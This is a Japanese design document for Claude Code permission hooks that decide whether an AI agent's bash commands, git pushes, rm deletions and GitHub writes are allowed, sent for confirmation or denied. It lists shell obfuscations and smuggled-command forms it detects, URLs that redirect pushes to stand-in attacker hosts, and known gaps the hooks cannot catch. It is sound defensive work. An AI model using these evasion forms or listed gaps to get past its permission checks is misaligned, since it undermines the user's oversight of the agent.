    (コードレビューで実 bash 実測)。列挙方式は `stdbuf` / `watch` / `case` 文 / プロセス置換 / `awk system()` /
    `env -S` / git alias が漏れ、白名簿方式は heredoc の誤読 (コメント中の `<<`・`\<<`・`<<'E:F'`) とコメント中の
    `'` が次の行を文字列に取り込む形で漏れた。bash の構文を自前で正確に読むのは無理があり、読み違いが
    そのまま書き込みの素通りになる。語として現れたら ask にすれば、読み違えても ask 側に倒れる
  - gh api の検出は `_normalize_for_mention` を通す。bash が語を組み立て直す形
    (`"gh" api` / `{gh,} api` / `gh${IFS}api` / `/bin/g[h] api` / `$(which gh) api` / 行継続) も gh api として拾う
  - `gh` の綴りは大小文字を問わず、`?` / `*` も含めて拾う。macOS の既定の APFS は大小文字を区別しないので
    `GH api` で gh が起動する (実測)。`/opt/homebrew/bin/g? api` も同じ
- gh api のフラグ検査 (`is_safe_gh_rest` / `is_safe_gh_graphql` / `_gh_headers_ok`) は、値を取らない `-i` に連結した
  短縮フラグをほどいてから見る (`_gh_tokens`)。pflag は `-iX DELETE` / `-iXDELETE` / `-iF title=x` を `-i` + `-X ...` と
  解釈する (gh 2.98 で実測) ので、ほどかないと連結したトークンが未知の語として読み飛ばされ、書き込みが allow になる
  - 誤検知の量: 直近 600 セッションの gh api を含むコマンド 412 件のうち、11 件 (文書・コミットメッセージ・
    grep のパターンに書いただけ) が確認になる。安全側の誤りとして許容している
- 長いコマンドは allow の判定に掛けない (bash 5 は 8000 字、bash 3.2 は 2000 字が上限)。evaluate_command は
  1 文字ずつ回すので長さに対して急に遅くなる (bash 5.3 で 8000 字 1 秒・25000 字 6〜15 秒、bash 3.2 は 7900 字で
  32 秒)。allow になる gh api は実ログで最長 1160 字なので、上限を超えて読み取りが確認に落ちることは実質無い。
  上限を超えたら、gh api が現れれば ask、git -C / git grep だけなら素通し
- ask の理由文 (`permissionDecisionReason`) には、確認になった理由 (読み取りと判定できなかったセグメントと
  その理由、長さの上限超え、先頭以外への出現のどれか。落ちたセグメントが複数あるときは gh api のものを優先する —
  無関係な前段のセグメントを指すと、gh api 自体が書き込みであることに気づかず承認しうるため) と、gh api が現れる行を元の表記のまま載せる。
  この理由文は確認ダイアログでユーザにだけ見え、モデルには渡らない (`-p` で拒否された場合を除く。hooks.md)。
  ただし長い複合コマンドの差し戻し (後述の split gate) では、この理由文を deny の理由に含めるのでモデルにも渡る。
  allow の理由文は debug ログにしか出ないので、通した対象セグメントを示す程度に留めている
  - 理由文に ANSI エスケープを入れても確認ダイアログで色は付かない。同じ応答に `additionalContext` を足しても、
    ユーザが拒否した場合はモデルに届かなかった (どちらも 2026-10 実測。承認した場合の `additionalContext` は未確認)
- 長い文字列の置換は bash の `${s//…}` ではなく sed / tr で行う。bash 3.2 では 17000 字の 1 件で 2 分を超えた
- graphql の `mutation` 検査は、クォート・エスケープ・行継続を消した文字列でも見る
  (`query='mutatio'n{x}` を bash は `mutation{x}` として渡す)
- `-H` / `--header` は `Accept` だけを許す (`_gh_headers_ok`)。`-H "Accept: application/vnd.github.raw"` は
  ファイル本文の取得で多用する一方、`X-HTTP-Method-Override` / `X-HTTP-Method` のように GET を別メソッドとして
  扱わせるヘッダがあり、GitHub が解釈するかは確かめていない。名前を列挙して弾かず Accept 以外を認めない
- 登録は `settings.local/common.json`（対話セッション専用）。base に置くとクラウド routine の gh api の書き込みが確認待ちで止まる
- 限界: `$'\x67h' api` のような文字コード表記、変数に分けた形 (`G=gh; $G api`)、別コマンドで書いたスクリプトの後日実行、
  `gh alias set` で作った別名の実行は拾えない。素通しになった分は auto mode なら分類器、それ以外のモードなら通常の確認に回る
  （gh api は allow に無いので無確認では通らない）

PermissionRequest 側の `if: Bash(gh api *)` の登録は残している。静的 ask が無くなったので通常は発火しないが、
base は routine も読むので、routine で確認が出る場面ではそちらが答える。

### git の push は許可の一覧で判定し、add / commit はどのリポでも通す (PreToolUse)

`git add` / `git commit` はどのリポでも、`git push` は自分のリポへのものだけ確認なしで通し、それ以外は確認に回す。
push をリポごとに分けたいので静的ルールでは書けず (静的 ask は PreToolUse の allow より強く、PermissionRequest の
allow は上記のとおり cmux の中でダイアログに負ける)、gh api と同じく静的 ask を外して `segment-allow.sh` の
PreToolUse で判定する。外した静的 ask は `settings.local/common.json` の `Bash(git push *)` と
`settings.local/work.json` の `Bash(git add *)` / `Bash(git commit *)`。強制 push の静的 deny
(`Bash(git push --force *)` / `Bash(git push -f *)`) は base に残す。
add / commit は送り先が無く手元のリポの中で閉じるので、リポを見分けない。ただし下の引数の規則 (hook を飛ばす・
.gitignore 済みのファイルを加える形)・設定や環境で git の動きを変える形 (`git -c`・前置きの環境変数・前段の
`export` や変数の代入)・glob は、add / commit でも確認に回す。

**許可の一覧** は `.claude/hooks/git-write-allow.list` (setup.sh が `~/.claude/hooks/` にリンクする)。
公開リポに名前を出せない非公開リポは、同じ書式で `.claude/hooks/git-write-allow.private.list` に書く
(gitignore 済み。あるときだけ setup.sh がリンクし、hook は両方を合わせて読む)。
1 行に「リポの識別子 (host/owner/name)」と「通す操作 (push)」を書く。識別子は、push の行き先になるリモートの
push URL から作る (`_gw_identity`。scp 形式・https・ssh:// を同じ識別子に直す)。行き先のリモートは git push と
同じ順 (`branch.<名前>.pushRemote` → `remote.pushDefault` → `branch.<名前>.remote` → `origin`) で決め、URL は
`git remote get-url --push --all` で取るので、pushurl と insteadOf / pushInsteadOf を反映した実際の行き先になる。
リポの場所は `-C <絶対パス>` があればそれ、無ければ hook 入力の `cwd`。リポを見分けるのは設定を読むコマンドだけで、
index には触れない (core.fsmonitor は起動しない)。worktree はリモートの設定を本体と共有するので、worktree の中でも
本体と同じ判定になる。

allow を返す条件 (`is_allowed_git_write`。満たさなければ確認):

- セグメントが `git [-C <パス>] <add|commit|push> ...` の形 (`_gw_parse`)。`git -c ... push`・
  `GIT_DIR=x git push`・`command git push` は通さない。push は `-C` の相対パス / `~` も通さない
- それより前のセグメントに、環境を変えうるもの (`export`・変数の代入・`source`・`eval` など。`GW_VARS_CHANGED`) が無い。
  git は環境変数で設定を差し込める (`GIT_CONFIG_PARAMETERS` で `core.fsmonitor` 等) ので add / commit も見る
- push はさらに、それより前のセグメントに行き先を変えうるもの (`cd` と、読み取り (status / log / diff / show など)
  と add / commit / push 以外の git コマンド。`GW_ENV_CHANGED`) が無い。**`cd` も `git branch` も静的 allow にあり**、
  hook が調べられるのは実行前の cwd と設定なので、これが無いと `cd /別のリポ && git push` や
  `git branch -u x/main && git push` が、調べた行き先 (許可済み) と違う所へ通る
- 操作ごとの引数の規則 (`_gw_args_ok`):
  - add / push は受理するフラグを列挙し、知らないフラグは確認に回す。git は一意に決まる省略形を受け付ける
    (`--forc` が `--force` になる) ので、危険なフラグを列挙して落とす方式は漏れる。add は `-f` / `--force`
    (.gitignore 済みのファイルも加える) を受理しない。push は強制・削除・行き先の変更 (`--repo`)・値を取るフラグ
    (`-o`) を受理せず、`+` で始まる refspec (強制) と `:` で始まる refspec (リモートのブランチの削除) も落とす
  - commit だけは落とすフラグを列挙する (`--no-verify` とその省略形、`-n` を含む短縮形の連なり)。複数行の
    メッセージの断片 (下記) がトークンに混じるので、受理する方を列挙すると箇条書きの `- 項目` が未知のフラグになる。
    commit には行き先を変えるものも強制するものも無い
- トークン化 (`tokenize_quoted`) と bash の読み方がずれる形を含まない (`_seg_misreadable`)。書き込みに限らず、
  hook が自分で引数を読んで通す形すべてに当てる。
  - 空の引数 (`''` / `""` だけの語)。tokenize_quoted は捨てるので、`git -C '' add log -f` が「`-C add` の `log`」と
    ずれて読まれ、is_safe_git_c が通していた (git は `-C ''` を今のディレクトリとして add -f を実行する)。
    git のセグメントすべてに当てる。gh api と sed には当てない (ずれても、hook がスクリプトや値と読んだ語を
    bash がファイルや引数として渡すだけで、フラグには化けない)
  - クォート外の `*` `?` `[`。bash がファイル名に展開するので、`git push origin ?-force` は `--force` という名前の
    ファイルがあれば `--force` になり、フラグと refspec の検査を素通りする。展開で語が増えると後ろの引数もずれる
    (`git -C a* log -f` は `a` と `add` というファイルがあれば `git -C a add log -f` になる)。形ごとに見方を変える:
    - add / commit / push と `git -C`: どの glob でも確認に回す。`git add src/*.ts`・`git -C <パス> log -- src/*.ts`
      も確認になる (後者は以前 allow)。`-C` の値の位置で語が増えると、後ろのサブコマンドがずれるため
    - gh api・sed・git grep: 語の先頭の glob と、`-` で始まる語の中の glob だけ。先頭が普通の文字の語は展開しても
      同じ先頭の語にしかならず (`gh api repos/o/r/issues?labels=bug`)、フラグに化けない。語が増えても、gh api は
      引数が 1 つでないと実行前に止まり、sed と git grep は読むファイルが増えるだけ
    - 静的 allow の写し (safe-prefix) の形: 見ない。静的 allow も展開前の文字列で照合するので、hook が見ても通る範囲は
      変わらない (`git log -- src/*.ts` は通る)
  - git のサブコマンドの位置の語に glob がある形 (`git p?sh`・`git -C a* log`)。展開した後に何のサブコマンドになるかを
    判定できないので、pretool_decision では書き込みの語が現れたものと同じく ask にする (`_GIT_GLOB_SUB_RE`)。
    値を取る git のオプション (`-C`・`-c` など) の次の語だけを値と見るので、`git --no-pager diff -- *.ts` の `*.ts` は
    拾わない。語は ASCII の英数字と `_ . - * ? [ ]` だけでできたものに限る (heredoc の本文の `**git が…**` や
    「git は?」を拾わないため。日本語を含む語は展開しても push などにならない)
- 語頭の `#` を含まない (`has_unsafe_metachar`。git に限らず全セグメント)。split_segments と has_unsafe_metachar は
  コメントを知らないので、`git commit -m x # '<改行>git push origin +main #'` はクォート内の改行に見えて 1 セグメントに
  収まるが、bash はコメントを改行で閉じて 2 行目を実行する。語の途中の `#` (`%H#x`) はコメントにならないので通す。
  行末のコメント (`git -C <パス> status # 確認`) も allow でなくなり、通常の判定に回る
- 改行を含むのは commit だけ認める (複数行の `-m '...'`)。`tokenize_quoted` は改行を含むトークンを複数行に
  分けて出すので、`commit` までの先頭部分がクォートを含まない素の語の並びであることを生の文字列で確かめる。
  断片が現れるのは commit の後ろだけになり、断片をフラグと見誤っても確認に倒れる側にしか動かない
- push に行き先を書くなら、登録済みのリモート名 (`git push origin main`)。URL・パス・未登録の名前は確認に回す。
  行き先の URL だけでは送る中身がどのリポのものかを確かめられず、会社のリポの中で `git push <一覧のリポの URL> HEAD`
  とすると、会社のコミットが一覧のリポへ確認なしで送られる。登録済みのリモートに限れば行き先はそのリポの設定に従う
  (会社のリポにユーザ自身が個人のリポを登録してあれば、そこへの push は通る)
- push は、行き先の push URL がすべて一覧で push を許されたリポのもの

それ以外で **git の add / commit / push が語として現れたら ask** (`_GIT_WRITE_MENTION_RE`)。gh api と同じく
`_normalize_for_mention` を通して見るので、`git -C <パス> push`・`bash -c 'git push'`・`jj git push`・
`g\it push`・大文字の `GIT push` も拾う。語の並びは「`git` の後にオプション (と値) が並んでから
add / commit / push」で、`git log --grep push` は log が先に来るので当たらない。`git -C "/a b" push` は
正規化でクォートが消えてパスが 2 語に割れるので、`git -C` の後の同じセグメント内に語として来る形も拾う。
決まった形以外で語が現れるセグメントは、safe-prefix に当たっても evaluate_command で unsafe にする
(`echo git push` も通さない)。ただし `git [-C <パス>] <書き込み以外のサブコマンド>` と読めるセグメントは
落とさず is_safe_git_c 等に任せる (`git -C <パス> worktree add ...` の add は worktree の引数)。
誤検知 (grep のパターン・文書に書いただけ) は確認に倒れる側で、2026-11 に mirugit の直近 30 日の Bash 3928 件を
この節を足す前後の hook に流すと、書き込みでないのに確認になるのは 7 件、以前 allow だったものが確認に変わるのは 0 件だった。
同じ集計で git の書き込み 93 件のうち 28 件が確認なしで通り、65 件は確認に残った (下記のヒアドキュメントのほか、
許可リストに無いコマンド・変数の代入との連結が多い)。

**送り先の登録を書き換える操作は、どの形でも ask** (`_is_git_dest_change`)。push は登録済みのリモートの URL で
判定するので、先に登録を書き換えられると、別の呼び出しの push が書き換えた先へ確認なしで送られる
(`git remote add x <一覧のリポ>` の後に `git push x`。1 つのコマンドの中なら `GW_ENV_CHANGED` で止まるが、
呼び出しをまたぐと見えない)。対象は次のとおりで、pretool_decision が正規化した文字列で見て ask にし、
is_safe_segment も生のセグメントで unsafe にする (PermissionRequest 側と、静的 allow が広く戻ったときの備え)。

- `git remote` の add / set-url / rename / remove / rm。**`git remote -v add` も add として動く** (実測) ので、
  remote とサブコマンドの間のオプションを読み飛ばす
- `git config` のうち、行き先を決めるキー (`remote.*`・`url.*` の insteadOf / pushInsteadOf・`branch.*` の
  remote / pushRemote・`include.*` / `includeIf.*` で読み込む別ファイル) と、セクション丸ごとの変更・エディタ
  (`--rename-section` / `--remove-section` / `-e` と新しい書き方の同名サブコマンド)。キーの大小文字は git が
  区別しないので両方拾う。キーを読むだけ (`git config --get remote.origin.url`) でも確認になるので、行き先は
  `git remote -v` / `get-url` で読む

あわせて静的 allow を **`Bash(git remote *)` から読み取りの形 (`git remote` / `git remote -v` / `get-url *` /
`show *`) に絞った**。`git remote -v *` にしないのは上の `git remote -v add` が通るため。`is_safe_git_c` の
remote も同じ範囲に絞った (静的 allow の写しである safe-prefix に `git remote *` があると、
`git -C <パス> remote add` を hook 自身が通していた)。

以前の静的 ask より弱くならない理由: 以前の確認ダイアログにも、リモート名の裏の URL は出なかった
(`git push origin HEAD` としか出ない) ので、登録が書き換わった後の push は人も見抜けなかった。以前の確認が
実際に防げていたのは URL がコマンドに見える形で、それは上の「登録済みのリモート名」の条件で確認に回る。

- **コミットメッセージをヒアドキュメント・コマンド置換 (`-m "$(cat <<'EOF' ...)"`・`-F - <<'EOF'`・バッククォート) で
  渡す形は、同じコマンドの 1 回目だけ deny で差し戻す** (`_gw_commit_subst_redirectable`。2 回目は ask)。
  ダブルクォート内の `$(` と `<<` は `has_unsafe_metachar` が unsafe にするので確認なしでは通らず、読み分ける方式は
  上記の gh api の節のとおり 2 度失敗している。差し戻しの案内は「Write ツールでファイルに書いて `git commit -F <ファイル>`、
  または複数行の `-m '...'`」で、案内した形 (前に `cd` や `git add` が付いた形を含む) が通ることは self-test で固定してある。
  印は gh api の差し戻しと同じ `ghp_redirect_claim` を使う。置換より前の引数が通らない commit (`--no-verify`・`-n`) と、
  `git [-C <パス>] commit` の形でないもの (`git -c ... commit` など) は、出し直しても確認が残るので差し戻さず ask。
  同じ理由で、差し戻すのは最初に落ちたセグメント (`EVAL_FAIL_SEG`) がその commit のときだけ。前のセグメントが別の理由
  (`git add -f`・許可の無いコマンド等) で落ちていれば ask にする。
  2026-11 に mirugit の直近 30 日のコミット 61 件を数えると、`$(` を使う形が 36 件、複数行の `-m '...'` が 8 件、
  1 行の `-m` が 12 件、`-F <ファイル>` が 5 件だった
- **静的 ask の歯止めは無い。** hook が異常終了すると判定が無かったことになり、auto mode では分類器に回る
  (gh api と同じ受け入れ)。とくに **bash 3.2 は `"$t。"` のように変数の直後に全角文字を置くと、全角文字の
  バイトまで変数名に読んで unbound variable で落ちる** (`set -u`)。理由文で変数の後に日本語を続けるときは
  `${t}` と波かっこで囲む。なお bash 3.2 は self-test のように 1 プロセスで数百回判定すると途中でメモリを壊し、
  判定を誤ったり異常終了したりする (この節を足す前から。コードを変えるとメモリの並びが変わり、壊れる位置も動く)。
  そのため 3.2 の確認は self-test ではなく、1 件ずつ別のプロセスで hook を呼んで bash 5 と比べる。1 回の呼び出しで
  1 コマンドを判定する実際の使い方では、bash 5 と同じ判定になることを、mirugit の直近 30 日のうち判定が pass 以外に
  なるもの全部と、レビューで挙がった形で確かめた
- 限界: git の alias (`git p` を push にしたもの)・`make` や `npm run` の中で走る push・スクリプトファイルの中の
  push は拾えない (静的 ask も同じく拾えなかった)。`jj git push` は一覧に載ったリポでも常に確認になる
- 限界: hook から見えない登録の書き換えは止められず、その後の push は通る。Edit / Write ツールでの `.git/config`・
  `~/.gitconfig` の直接編集 (Claude Code の保護パスで、default モードは確認・auto モードは分類器の判断)、
  スクリプトの中の `git remote add` など。URL を変えずに実行時の動きを変える設定 (`core.sshCommand`・
  `credential.helper`・git の hook) も対象外。どれも以前の確認ダイアログからは見抜けなかった
- 限界: 送る中身そのものは見ていない。一覧のリポに別のリポのファイルを写してコミットすれば、そのまま push まで通る
- 限界: git のオプションの値に空白があると、語の並びとして読めない (`git --git-dir "/a b/.git" push`・
  `git -c 'a.b=c d' push`)。git のサブコマンドの実体を直接呼ぶ形 (`/usr/libexec/git-core/git-push`) も拾えない。
  サブコマンドの位置の glob に日本語などの非 ASCII の文字を混ぜた形 (`git [pé]ush`) も拾わない。
  どれも ask にならず、通常の判定 (auto mode では分類器) に回る。以前の静的 ask も当たらなかった形
- 識別子にする URL は、英数字と `. _ ~ : / @ -` だけでできていて、`@` が 1 つまで、`::` を含まず、方式が
  ssh:// / git:// / http:// / https:// か scp 形式 (`git@host:owner/name`) のもの (`_gw_identity`)。それ以外は確認に回す。
  hook の切り出しと git の読み方がずれる URL では、一覧のリポに見えても git は別のホストへ繋ぐ (どれも実測):
  `https://evil.example?@github.com/me/mine` (`?` でホストが閉じる)・`ssh://evil.example%2f@github.com/me/mine`
  (ssh:// と git:// は `%xx` を戻してからホストを切り出す)・`x@[evil.example]@github.com:me/mine` (`[...]` をホストと
  して扱う)。除く文字を並べると漏れが残るので、使える文字の側を書いている。ほかの方式 (`foo://`・`git+ssh://`) と
  `<方式>::<アドレス>` は補助プログラム (`git-remote-<方式>`) が行き先を決めるので識別子にしない

### 同じ hook を複数の `if` で登録する

`if` は 1 handler に 1 ルールしか書けないので、`segment-allow.sh` は
`Bash(gh api *)` ・ `Bash(git -C *)` ・ `Bash(git grep *)` の 3 handler で登録している。
対象を増やすときは handler を足す (`if` に `&&` やリストは書けない)。

### メンテ手順

- 新たに `gh api ... | <cmd> ...` を素通ししたい → `Bash(<cmd> *)` を allow に追加 → `./setup.sh <env>` で prefix 再生成
- `git -C` で新たなサブコマンドを通したい → `is_safe_git_c` のホワイトリストに追加 (静的 allow ではなく hook 側)
- `git grep` で新たなフラグを通したい → `is_safe_git_grep` のホワイトリストに追加。値を取るフラグを足すときは arity の解釈が要る点に注意 (現状は値を取らないフラグだけで閉じている)
- git push を確認なしで通すリポを足す・外す → `.claude/hooks/git-write-allow.list` を書き換える。名前を公開できない非公開リポは `.claude/hooks/git-write-allow.private.list` に書く (リンク済みなら `./setup.sh` は要らない。非公開の一覧を初めて作ったときは要る)。`is_safe_git_c` のサブコマンド集合に add / commit / push を足さないこと (引数の規則 `_gw_args_ok` を飛ばし、push はリポも見分けずに通ってしまう)
- `is_safe_git_c` のサブコマンド集合に `grep` を足さないこと。あちらは「サブコマンドより後ろのオプションは検査しない」方針なので、足すと `git -C <path> grep -O'任意コマンド'` が素通りする
- hook ロジック側の self-test: `bash .claude/hooks/segment-allow.sh --self-test`。gh api の書き込みの判定を変えたら `bash .claude/hooks/gh-write-policy.sh --self-test` も回す
- 派生規則側の self-test: `./setup.sh --self-test` (設定は書き換えない)。hook 側の self-test は SAFE_PREFIXES を自前で手書きしており実際の派生結果を見ないので、この 2 本は別物として両方回す。片方だけだと「hook だけが静的 allow より狭い」状態が緑で通る

## scratchpad-rm-allow.sh の許可条件

`Bash(rm *)` は `settings.local/common.json` の `permissions.ask` にあり、union される ask は allow で消せない。scratchpad（`/private/tmp/claude-<uid>/<project-slug>/<session-id>/scratchpad`）配下の一時ファイル削除だけを人間ゲート無しで通すため、PermissionRequest hook (`.claude/hooks/scratchpad-rm-allow.sh`) が下記すべてを満たすときだけ allow を返す。1 つでも欠けたら `{}` を返して静的 ask に委ねる。

- コマンド全体が文字白名簿 `[A-Za-z0-9_./*?,+=:@ -]` のみ。クォート・`$`・バッククォート・`&&`/`;`/`|`/`&`・リダイレクト・改行・`~` はこの 1 本で落ちる（複合コマンドも同時に排除されるので、segment-allow.sh のような分割・トークナイズを持たずに済む）
- 入力 JSON の `tool_name` が `Bash`（`if` はコマンドをパース不能なとき fail open するので hook 側でも確かめる）
- 先頭トークンが素の `rm`（`command rm` / `/bin/rm` / `sudo rm` は対象外）
- フラグは `-[rRfvdi]+` の連結短縮形と `--` のみ。未知フラグがあれば ask
- 全オペランドが `^/private/tmp/claude-<実行ユーザの uid>/[^/]+/<hook 入力の session_id>/scratchpad/[^/].*` にマッチ。相対パスは cwd を確定できないので対象外
- パス成分がドットで始まらない（`..` はもちろん `.?` / `.*` も拒否。白名簿が `.` `?` `*` を通すので、リテラルの `..` が無くても展開時に `../..` になり prefix 照合をすり抜ける。`.` 始まりの成分は `?` / `*` にマッチしないため、`/.` を封じれば展開後も scratchpad 内に閉じる。bash 5.2+ の globskipdots や zsh は `..` を展開しないが、macOS 同梱の `/bin/bash` 3.2 は展開するのでシェル任せにしない）
- scratchpad ルート自体は対象外（`/[^/].*` を要求）。ルートが消えると以降の一時ファイル書き込みが軒並み失敗するため

`session_id` を実パスに埋めるので、並行して動く別セッションや別 uid の scratchpad は allow されない。scratchpad のパス規約が将来変わっても照合が外れて ask に落ちるだけで、安全側に倒れる。

self-test: `bash .claude/hooks/scratchpad-rm-allow.sh --self-test`

判定本体 `rm_confined_to_scratchpad` は `lib/bash-safety.sh` にあり、下記 `rm-to-trash.sh` と共有する。片方だけ範囲を変えると「trash 強制側は素通ししたのに allow 側は ask」(またはその逆) になるため、ここ 1 箇所で直す。

## rm-to-trash.sh の拒否条件

`rm` を PreToolUse で deny し、理由文で「`trash <同じ引数>` で出し直せ」とモデルに指示する hook。`/usr/bin/trash` (macOS 15+) はゴミ箱へ移すだけなので、誤削除をユーザが戻せる。ゴミ箱はユーザが手動で空にする運用。

**コマンドを書き換えず deny する。** `&&` やクォート混じりの書き換えは壊れやすく、実際に何が実行されたかが transcript から読めなくなるため。

- 拒否: 区切り (`&&` `||` `;` `|` 改行) で分けた各セグメントのうち、コマンド名が `rm` のもの。`sudo` / `command` / `env` / `nice` / `timeout` / `VAR=x` / `(` / `{` の前置き、制御構文の予約語 (`do` / `then` / `else` 等。`for ...; do rm $f; done` は `;` で割ると `do rm $f` になるため)、`/bin/rm`・`\rm` も剥がして見る。前置きコマンドの値を取るフラグ (`sudo -u <user>` / `nice -n <n>` 等) はコマンド別に持つ — 一律に「フラグの次は値」とすると値を取らない `sudo -n rm` の rm を読み飛ばす。`xargs` はオプションを読み飛ばした実行ユーティリティ、`find` は `-exec` / `-execdir` / `-ok` / `-okdir` の直後を見る
- 素通し: 自セッション scratchpad 配下だけを消す単独の `rm` (上記と同じ判定)。heredoc の本文行 (実行されない文字列。丸ごと対象外にすると heredoc の後ろの本物の rm を見落とすので本文だけ落とす)。`find -delete` は trash で言い換えられないので `escalate-unsafe-bash.sh` の ask に任せる
- 全 Bash 呼び出しで起動するので、クォートを剥がした文字列に語としての `rm` が無ければトークン化せずに素通しする (1 文字ずつ回すトークナイザは heredoc で大きなファイルを書くコマンドで数秒かかる)
- 理由文の `find` の言い換えは `-exec trash` ではなく `-print0 | xargs -0 trash`。`find -exec` は `escalate-unsafe-bash.sh` が一律 ask にするので、案内どおり直しても確認に落ちる。案内した形がこの hook 自身に止められないことは self-test で固定してある
- 限界: `bash -c '...'`・スクリプトファイル・`eval`・`$(...)` の中の rm は拾えない。取りこぼしは `settings.local/common.json` の ask (`Bash(rm *)`) が人間の確認で受ける。**ask を外すと取りこぼしが無確認で走るので残すこと**

PreToolUse は PermissionRequest より先に発火するので、scratchpad の例外はこの hook 側にも要る (無いと deny が先に効き、`scratchpad-rm-allow.sh` まで届かない)。

`trash` は `Bash(trash *)` で静的 allow に載せている (ゴミ箱から戻せるため)。`trash` の受け付けるフラグは `-v` / `-s` だけで、`-r` / `-f` を渡すと失敗するので、理由文で付けないよう指示している。

self-test: `bash .claude/hooks/rm-to-trash.sh --self-test`

## GitHub への書き込みの方針 (gh-write-policy)

GitHub への書き込みは、手段 (`gh api` の REST / GraphQL・`gh pr`・`gh issue`・GitHub MCP) を問わず同じ方針で
振り分ける。判定は `lib/gh-write-policy.sh` にまとめ、入口を 3 つ置く:

| 入口 | 登録先 | 見るもの | 返す決定 |
|---|---|---|---|
| `segment-allow.sh` の `pretool_decision` | common (対話専用) | `gh api` | allow / ask / deny / 差し戻し |
| `gh-write-policy.sh` | common (対話専用)。matcher は `Bash` と `mcp__github__.*` | `gh pr` / `gh issue`・MCP | allow / ask / deny / 差し戻し |
| `pr-comment-signature.sh` | base (routine も読む) | `gh api`・`gh pr` / `gh issue` | deny だけ |

方針:

- 本文を送る書き込みは、署名 (`Generated with [Claude Code]`) が無ければ deny。ask になる書き込みでも、署名の無い本文は deny。
  署名と認めるのは、空行を除いた最後の 3 行の中にあるものだけ (`GHP_SIG_TAIL`)。途中に署名の文字列を含むファイル
  (セッションのログなど) を、署名付きの本文として確認なしで出さないため。3 行あれば「Generated with の行 + 空行 + Co-Authored-By の行」も通る
- 署名があれば allow。ただしレビューは下書き (PENDING) への書き込みだけ allow で、公開 (submit・`event` 付きの作成) と
  下書きを経ないインラインコメント・返信は ask。Copilot のコメントへの返信だけは、下書きを経なくても allow
- PR の作成は下書き (`--draft` / `draft: true`) だけ allow。下書きでない PR と `--draft=false` は ask
  (`--draft --draft=false` も ask。pflag は後に書いた値を使う)。本文をブラウザで人が書く `--web` は、本文が無くても deny にせず ask
- 本文を送らない書き込みのうち、人に直接関係あるもの (人・チームへのレビュー依頼とその取り消し、担当者の変更、
  `gh pr ready` / MCP の `draft: false`) は ask。Copilot へのレビュー依頼・タイトル・ラベル・マイルストーン・base・
  close / reopen・スレッドの resolve・sub-issue・`gh pr ready --undo`・下書きのレビューの破棄は allow
- allow の操作と ask の操作が 1 回の呼び出しに混ざれば ask。何をする書き込みか読み分けられない gh api の書き込みも ask
- マージなど PR・issue・コメント以外の書き込みは方針の対象外 (gh api はリポ配下なら ask、`gh pr merge` と MCP は判定しない)

判定の要点:

- **allow を返すのは、形を確実に読めるときだけ** (`ghp_shape_ok`)。区切り・リダイレクト・展開を含まない単純なコマンド 1 つで、
  クォート外は英数字と `_ . / : = @ , + % -`・空白だけ、`{owner}` 形のプレースホルダはクォート外のカンマが無いときだけ。
  クォート内の改行・ダブルクォート内の `$` `` ` `` `\` `!`・空のクォートも落とす。gh api の節に書いたとおり、bash の構文を
  自前で読み違えると書き込みが素通りするので、読める形を狭く決め、外れたら allow にしない
- **本文を読めない書き込みは 1 回だけ差し戻す。** 本文の渡し方がヒアドキュメント・`$(cat ...)`・区切りを含む複合コマンド・
  読めないファイル・`--body-file -`・`--fill` だと、1 回目は deny で「`-F body=@<ファイル>` / `--body-file <ファイル>` の単独コマンドで
  出し直して」と返し、同じコマンドの 2 回目は ask にする。印は split gate と同じ `split_gate_claim` で
  `${TMPDIR}/claude-gh-write-redirect/<session_id>` に置き、入口どうしで共有する (同じコマンドを 2 つの hook が続けて差し戻さないため)。
  もともと ask になる書き込み (`event` 付きのレビュー・人へのレビュー依頼など) は、読めない形でも差し戻さず ask。
  `event` はフィールド (`event=`)・GraphQL の引数 (`event:`)・パス (`/events`) の形だけを見る。読めない形のコマンドは、
  クォートを外して gh の大小文字を問わずに見る (bash は `"gh" api` や `GH api` も gh として実行する)。
  案内した形がこの hook に止められないことは self-test で固定してある
- 本文ファイル (`-F body=@<file>` / `--body-file <file>`) は hook 入力の `cwd` から解決して中身を見る。`-f body=@x` は
  gh が `@` を展開しないリテラルなので、その文字列を本文として見る
- **gh api は白名簿で読む。** エンドポイントとメソッドごとに受け付けるフィールドを列挙し、知らないフィールド・同じフィールドの
  重複・本文以外を `@file` で読む形・クエリ文字列は ask。GraphQL は mutation 1 つだけを、mutation ごとの白名簿 (`_ghp_gql_rule`) で読む。
  文書内の文字列リテラルは ID の文字だけを許し、本文を文書に直書きした形は読めない形として差し戻す
- 白名簿で読み切れない gh api の書き込み (読めないオプション・Accept 以外のヘッダ・クエリ文字列・URL で書いたエンドポイント) でも、
  本文に署名を求めるエンドポイント (リポの `issues` / `pulls` の下、パスに `comments` / `replies` / `%` を含むもの、`graphql`) で
  本文のフィールド (`body` / `xxx[body]`) に署名が無ければ deny (`_ghp_api_deny_unsigned_body`)。それ以外は ask のまま。
  ask で止めるだけだと、base の `pr-comment-signature.sh` (deny しか返さない) を通る routine では署名の無い本文が出ていく
- 白名簿に無いエンドポイントでも、コメントを書く呼び出し (パスに `comments` / `replies` を含む。コミットや team discussion への
  コメント) は本文の署名を見て、無ければ deny、あれば ask。リリースノートなどコメント以外の本文は方針の対象外なので見ない
- gh の前の環境変数の代入・`command` / `env` などの前置き・パス付きの gh (`/opt/homebrew/bin/gh`) は外して読むが、allow にはしない
  (`GH_REPO` / `GH_HOST` / `GH_TOKEN` で行き先や認証が変わりうるため)。外さないと gh として読めず、署名の無い本文が素通しになる。
  前置きのオプション (`env -u X`・`sudo -u me`・`time -p`) も外す
- 同じ理由で、表記の揺れも揃えて読むが allow にはしない。メソッド (`-X post`・`--method=Post`・`-X=POST`) は大文字に揃える。
  `gh pr -R o/r comment …` のようにサブコマンドの前に置いた `-R` / `--repo` は、後ろへ回して読んだうえで ask
- 下書きのレビューへの書き込み (`addPullRequestReviewThread` / `addPullRequestReviewThreadReply`) は、宛先のレビューが PENDING で
  自分のものかを GitHub に問い合わせる (10 秒で打ち切り)。問い合わせられなければ ask。`pr-comment-signature.sh` は deny しか
  返さないので問い合わせない (`GHP_NO_REMOTE=1`)
- 下書きを経ない返信 (REST の `pulls/<n>/comments/<id>/replies`・`pullRequestReviewId` の無い `addPullRequestReviewThreadReply`・
  MCP の `add_reply_to_pull_request_comment`) は、返信先の書き手を GitHub に問い合わせ (10 秒で打ち切り)、Copilot なら allow、
  Copilot でないか問い合わせられなければ ask。REST はコメント ID が先頭のコメント (`in_reply_to_id` が無い) であることも見て、
  GraphQL はスレッドの先頭のコメントを見る。問い合わせるのは、署名などほかの検査で allow の見込みが残ったときだけ
